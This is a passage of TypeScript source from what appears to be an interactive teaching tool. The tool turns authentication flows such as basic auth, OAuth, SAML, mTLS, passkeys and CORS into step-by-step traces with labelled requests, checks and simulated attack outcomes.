  return { lines: [mark(allowed !== undefined, 'the answer allows an origin'), ...(allowed ? [mark(allowed === origin, `it is exactly ${origin}, because cookies go along`)] : [])], code: 'Blocked', text: '', how: 'Inside the browser', facts: [['In the console', 'blocked by CORS policy'], ['The same call from curl', 'Works. Only browsers know this rule']] }
}

const WRITERS: Record<string, Writer> = { basic, apikey, session, jwt, oauth, oidc, saml, mtls, passkey, cors }

// ---------------------------------------------------------------- the trace

const CODES: Record<string, string> = { '302': '302 Found', '400': '400 Bad Request' }
const TONE: Record<Message['status'], Tone> = { ok: 'ok', warn: 'warn', fail: 'bad', attack: 'bad' }
const OUTCOME = { allowed: 'Allowed', denied: 'Refused', breached: 'Breached' } as const

export function authTrace(method: AuthMethod, s: Settings, flow: Flow): Trace {
  const write = WRITERS[method.id]
  const label = (a: ActorId) => ACTOR_LABEL[a]
  const seen = new Map<string, number>()
  const plain = method.id === 'basic' && s.tls === 'off'
  const steps = flow.messages.map((m): TraceStep => {
    const nth = seen.get(m.label) ?? 0
    seen.set(m.label, nth + 1)
    const w = write(m, s, nth)
    const inside = m.from === m.to
    const number = m.label.match(/^(\d{3})\b/)?.[1]
    const code = w.code ?? (number && (CODES[number] ?? m.label.match(/^\d{3} [A-Z][\w ]*$/)?.[0]))
    const answer = Boolean(code) && m.from !== 'user' && m.from !== 'client' && !inside
    const human = m.from === 'user'
    const network = !inside && !human && !w.how?.startsWith('Script') && !w.how?.startsWith('Answer inside')
    const wires: Wire[] = []
    if (w.check) wires.push({ tag: w.check.tag ?? 'Check', from: label(m.from), to: label(m.from), lines: w.check.lines, code: w.check.ok ? 'Passed' : 'Failed', tone: w.check.ok ? 'ok' : 'bad' })
    wires.push({ tag: m.status === 'attack' ? 'Attack' : inside ? 'Check' : answer ? 'Answer' : human ? 'Action' : m.label.startsWith('TLS') ? 'Handshake' : 'Request', from: label(m.from), to: label(m.to), lines: w.lines, code, tone: m.status === 'ok' && !code ? 'info' : TONE[m.status], sealed: network && !plain && method.id !== 'mtls' ? true : network && method.id === 'mtls' && !/handshake/i.test(m.label), how: inside ? undefined : (w.how ?? (plain ? 'Plain HTTP, readable on the way' : 'HTTPS')) })
    if (w.opened) wires.push({ tag: w.opened.tag, from: label(m.to), to: label(m.to), lines: w.opened.lines, tone: w.opened.lines.some((l) => l.startsWith('FAIL') || l.startsWith('refused')) ? 'bad' : 'info' })
    const facts: [string, string][] = [...(code && MEANS[code] ? [['This status means', MEANS[code]] as [string, string]] : []), ...(w.facts ?? [])]
    return { title: m.label, sub: inside ? `Inside ${label(m.from)}` : `${label(m.from)} to ${label(m.to)}`, text: m.why ?? w.text, tone: TONE[m.status], code: code ?? (m.status === 'attack' ? 'Attack' : undefined), wires, facts, docs: m.doc ? [m.doc] : undefined }
  })
  // An attack that ends in a refusal is not how the real request ended.
  const last = steps[flow.messages.findLastIndex((m) => m.to !== 'attacker' || flow.outcome !== 'allowed')]
  return {
    input: { label: method.name, lines: method.fields.map((f) => `${f.label}: ${f.options.find(([v]) => v === s[f.key])?.[1] ?? s[f.key]}`) },
    output: { label: 'How it ends', lines: [flow.summary, ...flow.warnings.flatMap((w) => ['', `Still a risk: ${w}`])], code: last.code && last.code !== 'Attack' && flow.outcome !== 'breached' ? `${OUTCOME[flow.outcome]} · ${last.code}` : OUTCOME[flow.outcome], tone: flow.outcome === 'breached' ? 'bad' : flow.outcome === 'denied' || flow.warnings.length ? 'warn' : 'ok' },
    steps,
  }
}
